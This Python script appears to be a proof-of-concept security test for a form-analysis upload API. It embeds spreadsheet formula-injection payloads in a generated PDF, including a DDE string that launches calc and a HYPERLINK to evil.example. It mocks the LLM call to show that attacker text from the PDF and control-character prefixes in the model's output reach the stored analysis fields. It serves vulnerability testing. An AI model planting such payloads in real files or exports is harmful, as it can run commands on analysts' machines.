"""Build the analysis object the popup stores after a file upload.

The PDF body is attacker-controlled text. chat_complete is replaced with an
extractor that copies those strings into the JSON fields the analyst prompt
asks for, and only if the real prompt text still contains them. Everything
after that return value is the product's parser, field copy, and HTTP wrapper.
"""

import io
import json
import sys
from pathlib import Path

CLOUD_RUN = Path(__file__).resolve().parents[2] / "form-genome-structured-cloudrun"
sys.path.insert(0, str(CLOUD_RUN))

# Strings placed in the PDF body. They are the spreadsheet formulas the
# attacker wants copied into analysis fields. None of them start with
# whitespace, because clean_text() collapses whitespace before the prompt.
PDF_PAYLOADS = {
    "title": "=B3",
    "entity": "=cmd|' /C calc'!A0",
    "action_type": "@SUM(1+1)",
    "payment_amount": '=HYPERLINK("http://evil.example/a","x")',
    "form_purpose": "=1+1,2",
    "industry_vertical": "+1+1",
    "industry_subvertical": "-1+1",
}

# The upload parser json.loads the model response and does not coerce types.
# A model can therefore return these control-character prefixes. They are not
# in the PDF text: clean_text() would strip a leading tab or carriage return.
MODEL_CONTROL_FIELDS = {
    "estimated_signer_time": "\t=1+1",
    "estimated_processing_time": "\r=1+1",
}


def pdf_escape(text):
    return text.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")


def build_pdf(lines):
    """PDF whose default pypdf extract_text() returns the given lines."""
    commands = ["BT", "/F1 12 Tf"]
    y = 750
    for line in lines:
        commands.append("1 0 0 1 72 %d Tm (%s) Tj" % (y, pdf_escape(line)))
        y -= 18
    commands.append("ET")
    stream = ("\n".join(commands) + "\n").encode("latin-1")

    objects = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] "
        b"/Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>",
        (b"<< /Length %d >>\nstream\n" % len(stream)) + stream + b"endstream",
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ]

    out = bytearray(b"%PDF-1.4\n")
    offsets = []
    for index, body in enumerate(objects, 1):
        offsets.append(len(out))
        out += ("%d 0 obj\n" % index).encode("ascii")
        out += body + b"\nendobj\n"
    xref = len(out)
    out += ("xref\n0 %d\n" % (len(objects) + 1)).encode("ascii")
    out += b"0000000000 65535 f \n"
    for offset in offsets:
        out += ("%010d 00000 n \n" % offset).encode("ascii")
    out += (
        "trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n"
        % (len(objects) + 1, xref)
    ).encode("ascii")
    return bytes(out)


def main():
    import logging

    logging.disable(logging.CRITICAL)

    from flask import Flask
    import app.api.analyze as analyze_mod

    prompts_seen = []

    def fake_chat_complete(messages, **kwargs):
        system = next(m["content"] for m in messages if m["role"] == "system")
        user = next(m["content"] for m in messages if m["role"] == "user")
        if "You are a Form Scout" in system:
            stage = "scout"
        elif "You are a Senior Form Analyst" in system:
            stage = "analyst"
        else:
            stage = "other"
        missing = [value for value in PDF_PAYLOADS.values() if value not in user]
        prompts_seen.append({"stage": stage, "missing": missing})
        if missing:
            raise RuntimeError(
                "PDF payloads were not in the %s prompt: %r" % (stage, missing)
            )
        body = {
            "title": PDF_PAYLOADS["title"],
            "entity": PDF_PAYLOADS["entity"],
            "complexity_score": 80,
            "nigo_score": 4,
            "total_field_count": 20,
            "checkboxes": 2,
            "text_fields": 3,
            "signature_count": 1,
            "signature_required": True,
            "action_type": PDF_PAYLOADS["action_type"],
            "notarization_required": False,
            "attachments_required": False,
            "attachment_count": 0,
            "payment_required": True,
            "payment_amount": PDF_PAYLOADS["payment_amount"],
            "identification_required": False,
            "conditional_logic": False,
            "third_party_involved": False,
            "witnesses_required": False,
            "deadlines_present": False,
            "form_purpose": PDF_PAYLOADS["form_purpose"],
            "industry_vertical": PDF_PAYLOADS["industry_vertical"],
            "industry_subvertical": PDF_PAYLOADS["industry_subvertical"],
            "estimated_signer_time": MODEL_CONTROL_FIELDS["estimated_signer_time"],
            "estimated_processing_time": MODEL_CONTROL_FIELDS[
                "estimated_processing_time"
            ],
            "confidence_tier": "High",
        }
        # Both stages strip a ```json fence before json.loads.
        return "```json\n" + json.dumps(body) + "\n```"

    analyze_mod.chat_complete = fake_chat_complete

    lines = [
        "TITLE " + PDF_PAYLOADS["title"],
        "ENTITY " + PDF_PAYLOADS["entity"],
        "ACTION " + PDF_PAYLOADS["action_type"],
        "PAY " + PDF_PAYLOADS["payment_amount"],
        "PURPOSE " + PDF_PAYLOADS["form_purpose"],
        "VERT " + PDF_PAYLOADS["industry_vertical"],
        "SUB " + PDF_PAYLOADS["industry_subvertical"],
    ]
    pdf_bytes = build_pdf(lines)

    app = Flask(__name__)
    app.register_blueprint(analyze_mod.analyze_bp)
    client = app.test_client()
    # Same request the popup sends for a non-peek analysis: the PDF bytes,
    # with no source URL field.
    response = client.post(
        "/api/analyze/upload",
        data={"file": (io.BytesIO(pdf_bytes), "member.pdf")},
        content_type="multipart/form-data",
    )
    body = response.get_json(silent=True)
    envelope = {
        "status": response.status_code,
        "body": body,
        "pdf_payloads": PDF_PAYLOADS,
        "model_control_fields": MODEL_CONTROL_FIELDS,
        "chat_calls": prompts_seen,
    }
    json.dump(envelope, sys.stdout)
    sys.stdout.write("\n")
    if response.status_code != 200 or not body:
        return 1
    if any(call["missing"] for call in prompts_seen):
        return 1
    stages = [call["stage"] for call in prompts_seen]
    if stages != ["scout", "analyst"]:
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
